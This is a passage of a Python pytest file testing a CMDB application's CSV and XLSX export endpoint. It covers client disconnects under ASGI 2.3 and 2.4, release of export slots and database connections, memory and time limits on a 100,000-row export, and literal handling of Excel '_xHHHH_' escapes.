                yield from routes(list(inner.routes))
            else:
                yield item

    app = create_app(Settings(database_url="postgresql://?host=/x"))
    route = next(r for r in routes(list(app.routes)) if getattr(r, "path", None) == "/exports/cis")
    assert reads_only(route) and not is_read_only(route)
    assert not reads_only(None) and not reads_only(object())


def test_a_disconnected_reader_ends_the_export_and_gives_its_slot_back(estate: Estate) -> None:
    async def scenario(r: Running) -> None:
        raw = json.dumps({"query": {"class": "server"}}).encode()
        scope = {"type": "http", "asgi": {"version": "3.0", "spec_version": "2.4"}, "http_version": "1.1",
                 "method": "POST", "path": "/exports/cis", "raw_path": b"/exports/cis", "root_path": "",
                 "scheme": "http", "query_string": b"format=xlsx", "client": ("127.0.0.1", 1),
                 "server": ("testserver", 80), "app": r.app,
                 "headers": [(b"content-type", b"application/json"),
                             (b"content-length", str(len(raw)).encode())]}  # fmt: skip

        async def receive() -> Message:
            return {"type": "http.request", "body": raw, "more_body": False}

        async def send(message: Message) -> None:
            if message["type"] == "http.response.body" and message.get("body"):
                raise OSError("the reader went away")

        with pytest.raises(Exception):  # noqa: B017  (the server reports the reader that went away in its own way)
            await r.app(scope, receive, send)
        assert r.app.state.export_slots.free == 2
        assert (await fetch(r.app, {"class": "server"})).status == 200  # the pool is fine

    serve(Settings(database_url=estate.url), scenario)


# --- 100,000 rows ----------------------------------------------------------------------------------------------------

LARGE = 100_000
EXPORT_LIMIT_S = 60.0  # the time limit of an export (CAIRN_EXPORT_TIMEOUT_MS)
FLAT_BYTES = 64 * 1024 * 1024  # the peak of Python memory during an export of 100,000 rows


def test_100000_rows_export_within_the_time_limit_with_flat_memory(postgres: Postgres) -> None:
    url = _fresh(postgres, "export_large")

    async def first(api: Api) -> None:
        ok(await api("POST", "/cis", body={"class": "server", "name": "big-000000"}, headers=ACTOR), 201)

    run(Settings(database_url=url), first)
    with psycopg.connect(url) as conn:
        conn.execute(b"set session_replication_role = replica")  # test data only: no triggers, no history
        conn.execute(
            b"insert into cmdb.ci (class_id, name, org_id, lifecycle, criticality, attrs) "
            b"select c.class_id, 'big-' || to_char(g, 'FM000000'), c.org_id, 'active', 'medium', "
            b"jsonb_build_object('os_family', 'linux', 'cpu_count', g %% 64, 'notes', md5(g::text)) "
            b"from cmdb.ci c, generate_series(1, %s) g where c.name = 'big-000000'",
            (LARGE - 1,),
        )
        conn.execute(b"analyze cmdb.ci")
    columns = ["name", "class", "lifecycle", "organization", "criticality", "eol_status", "created_at", "id"]
    query: dict[str, object] = {"class": "server", "columns": columns}
    times: list[str] = []

    async def scenario(r: Running) -> None:
        for file_format in ("csv", "xlsx"):
            start = time.perf_counter()
            file = await fetch(r.app, query, keep=False, format=file_format)
            elapsed = time.perf_counter() - start
            assert file.status == 200
            assert elapsed < EXPORT_LIMIT_S, (file_format, elapsed)
            if file_format == "csv":
                assert file.crlf == LARGE + 1, "the header and every row"
            assert file.chunks >= LARGE // 1_000, "written block by block, not at once"
            # The same export, with the memory of Python traced: its peak stays far below the size of the file.
            tracemalloc.start()
            try:
                traced = await fetch(r.app, query, keep=False, format=file_format)
                _, peak = tracemalloc.get_traced_memory()
            finally:
                tracemalloc.stop()
            assert traced.size > 0 and peak < FLAT_BYTES and peak < traced.size, (file_format, peak, traced.size)
            # A tenth of the rows takes about the same memory: it does not grow with the rows.
            tracemalloc.start()
            try:
                small = await fetch(
                    r.app,
                    {**query, "where": {"field": "name", "op": "starts_with", "value": "big-00"}},
                    keep=False,
                    format=file_format,
                )
                _, small_peak = tracemalloc.get_traced_memory()
            finally:
                tracemalloc.stop()
            assert small.status == 200 and peak < small_peak * 3 + 4 * 1024 * 1024, (peak, small_peak)
            times.append(
                f"{file_format}: {LARGE} rows, {file.size / 1e6:.1f} MB in {elapsed:.1f} s; "
                f"Python peak {peak / 1e6:.1f} MB (10,000 rows: {small_peak / 1e6:.1f} MB)"
            )
        # One more item: over the limit, refused before the file starts.
        with psycopg.connect(url) as conn:
            conn.execute(b"set session_replication_role = replica")
            conn.execute(
                b"insert into cmdb.ci (class_id, name, org_id) select class_id, 'big-100000', org_id "
                b"from cmdb.ci where name = 'big-000000'"
            )
        over = await fetch(r.app, query)
        assert over.status == 422 and "more than 100,000 items" in over.json()["detail"], over.data  # type: ignore[operator]
        assert r.app.state.export_slots.free == 2

    serve(Settings(database_url=url), scenario)

    async def slow(r: Running) -> None:
        reply = await fetch(r.app, query)
        assert (
            reply.status == 503 and reply.json()["detail"] == "this export takes too long; add a class or a condition"
        )
        assert (await r.api("GET", "/cis?limit=1")).status == 200

    serve(Settings(database_url=url, export_timeout_ms=1), slow)
    print("\n".join(times))
    out = os.environ.get("CAIRN_EXPORT_TIMES")
    if out:
        Path(out).write_text("\n".join(times) + "\n", encoding="utf-8")


# --- Review: Excel escapes in a row, the reader of uvicorn (ASGI 2.3), a reader that stops reading ------------------


def _excel_reads(text: str) -> str:
    """What Excel shows for the text of a cell: each `_xHHHH_`, from left to right, is one character."""
    return re.sub(r"_x([0-9A-Fa-f]{4})_", lambda m: chr(int(m.group(1), 16)), text)


def test_excel_escapes_one_after_the_other_stay_literal() -> None:
    for text in ("_x0041_x0042_", "_x0041__x0042_", "a_x005F_b", "__x0041_", "_x004_", "_X0041_", "x0041_"):
        xml = export.xml_text(text)
        assert _excel_reads(xml) == text, (text, xml)


def _export_scope(app: FastAPI, spec: str, body: bytes, query_string: bytes) -> dict[str, object]:
    return {"type": "http", "asgi": {"version": "3.0", "spec_version": spec}, "http_version": "1.1",
            "method": "POST", "path": "/exports/cis", "raw_path": b"/exports/cis", "root_path": "",
            "scheme": "http", "query_string": query_string, "client": ("127.0.0.1", 1),
            "server": ("testserver", 80), "app": app,
            "headers": [(b"content-type", b"application/json"),
                        (b"content-length", str(len(body)).encode())]}  # fmt: skip


def _left_open(url: str) -> list[tuple[object, ...]]:
    """The connections of the database that are in a transaction or run a statement (none once an export ended)."""
    with psycopg.connect(url) as conn:
        return conn.execute(
            b"select state, query from pg_stat_activity where datname = current_database() "
            b"and pid <> pg_backend_pid() and backend_type = 'client backend' and state <> 'idle'"
        ).fetchall()


def _reader(
    body: bytes, gone_after: int | None
) -> tuple[Callable[[], Awaitable[Message]], Callable[[Message], Awaitable[None]]]:
    """The receive and send of a reader. With `gone_after`, it says it went away (ASGI 2.3) once that many blocks of
    the body were sent (0: at the start of the answer). Without, it stops reading at the first block and never says
    it went away."""
    gone = asyncio.Event()
    asked = False
    bodies = 0

    async def receive() -> Message:
        nonlocal asked
        if not asked:
            asked = True
            return {"type": "http.request", "body": body, "more_body": False}
        await gone.wait()
        return {"type": "http.disconnect"}

    async def send(message: Message) -> None:
        nonlocal bodies
        if message["type"] == "http.response.start" and gone_after == 0:
            gone.set()
        if message["type"] == "http.response.body":
            bodies += 1
            if gone_after is None:
                await asyncio.Event().wait()  # the reader reads no more: the first block never leaves
            elif bodies >= gone_after:
                gone.set()

    return receive, send


def test_a_reader_that_goes_away_under_asgi_2_3_ends_the_export_at_every_stage(estate: Estate) -> None:
    """uvicorn gives ASGI 2.3: Starlette listens for the disconnect and cancels the task that writes the file, also
    while it waits for the rows of the database. Each time the slot comes back and no transaction stays open."""
    raw = json.dumps({"query": {"class": "server"}}).encode()
    original = psycopg.AsyncServerCursor.fetchmany
    slow: list[bool] = [False]

    async def fetchmany(self: psycopg.AsyncServerCursor[Any], size: int = 0) -> list[Any]:
        if slow[0]:
            await asyncio.sleep(0.05)  # the reader goes away while the next block is read
        return await original(self, size)

    async def scenario(r: Running) -> None:
        for wait_in_fetch in (False, True):
            slow[0] = wait_in_fetch
            for after in (0, 1, 2):
                for query_string in (b"", b"format=xlsx"):
                    receive, send = _reader(raw, after)
                    await r.app(_export_scope(r.app, "2.3", raw, query_string), receive, send)
                    case = (wait_in_fetch, after, query_string)
                    assert r.app.state.export_slots.free == 2, case
                    # A block cancelled while it is read closes its connection (psycopg), and the pool opens another.
                    for _ in range(100):
                        stats = r.app.state.pool.get_stats()
                        if stats.get("pool_available") == stats.get("pool_size"):
                            break
                        await asyncio.sleep(0.05)
                    assert stats.get("pool_available") == stats.get("pool_size"), (case, stats)
                    assert _left_open(estate.url) == [], case
        slow[0] = False
        assert (await fetch(r.app, {"class": "server"})).status == 200

    psycopg.AsyncServerCursor.fetchmany = fetchmany  # type: ignore[method-assign]
    try:
        serve(Settings(database_url=estate.url), scenario)
    finally:
        psycopg.AsyncServerCursor.fetchmany = original  # type: ignore[method-assign]


def test_a_reader_that_stops_reading_loses_the_file_after_the_time_to_send_it(
    estate: Estate, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A reader that keeps the connection open but reads no more does not hold a slot and a transaction for ever."""
    from cairn.cmdb import api as cmdb_api

    monkeypatch.setattr(cmdb_api, "EXPORT_SEND_SECONDS", 0.5)
    raw = json.dumps({"query": {"class": "server"}}).encode()

    async def scenario(r: Running) -> None:
        for spec in ("2.3", "2.4"):
            receive, send = _reader(raw, None)
            start = time.perf_counter()
            with pytest.raises(TimeoutError):
                await asyncio.wait_for(r.app(_export_scope(r.app, spec, raw, b""), receive, send), 30)
            assert time.perf_counter() - start < 10, spec
            assert r.app.state.export_slots.free == 2, spec
            assert _left_open(estate.url) == [], spec
        assert (await fetch(r.app, {"class": "server"})).status == 200

    serve(Settings(database_url=estate.url), scenario)
